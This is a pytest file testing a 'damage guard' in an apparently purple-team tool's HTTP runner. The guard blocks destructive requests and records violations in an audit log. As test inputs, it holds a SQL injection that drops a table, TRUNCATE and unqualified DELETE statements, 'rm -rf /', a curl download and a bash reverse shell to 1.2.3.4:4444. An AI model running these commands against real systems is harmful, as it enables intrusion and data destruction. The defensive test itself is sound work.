"""M4.2: the damage guard blocks destructive requests and records a violation (FR-RUN-3)."""

from __future__ import annotations

import asyncio
import json
from pathlib import Path

import httpx

from purplebox.core.audit import AuditLog
from purplebox.runner.damage_guard import MAX_BODY_BYTES, check_damage
from purplebox.runner.tools.http import http_request


def test_destructive_patterns_are_blocked() -> None:
    assert check_damage("POST", "http://gate:8080/x", "'; DROP TABLE users; --") == "sql_drop"
    assert check_damage("POST", "http://gate:8080/x", "TRUNCATE orders") == "sql_truncate"
    assert check_damage("POST", "http://gate:8080/x", "DELETE FROM users") == "sql_delete_without_where"
    assert check_damage("POST", "http://gate:8080/x", "rm -rf /") == "shell_delete"
    assert check_damage("GET", "http://gate:8080/x?cmd=curl evil", None) == "download"
    assert check_damage("POST", "http://gate:8080/x", "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1") == "reverse_shell"
    assert check_damage("POST", "http://gate:8080/x", "x" * (MAX_BODY_BYTES + 1)) == "huge_body"


def test_safe_requests_pass() -> None:
    assert check_damage("GET", "http://gate:8080/api/products", None) is None
    assert check_damage("DELETE", "http://gate:8080/api/orders/2", "DELETE FROM orders WHERE id = 2") is None


def test_http_request_blocks_and_audits_a_violation(tmp_path: Path) -> None:
    audit = AuditLog(tmp_path / "audit.jsonl")

    async def run() -> dict:
        async with httpx.AsyncClient() as client:  # the guard blocks before the client is used
            return await http_request(
                method="POST",
                url="http://gate:8080/api/lookup",
                body="'; DROP TABLE users; --",
                client=client,
                audit=audit,
            )

    result = asyncio.run(run())
    assert result["blocked"] is True and result["violation"] == "sql_drop"
    line = json.loads((tmp_path / "audit.jsonl").read_text().splitlines()[0])
    assert line["kind"] == "violation" and line["payload"]["pattern"] == "sql_drop"
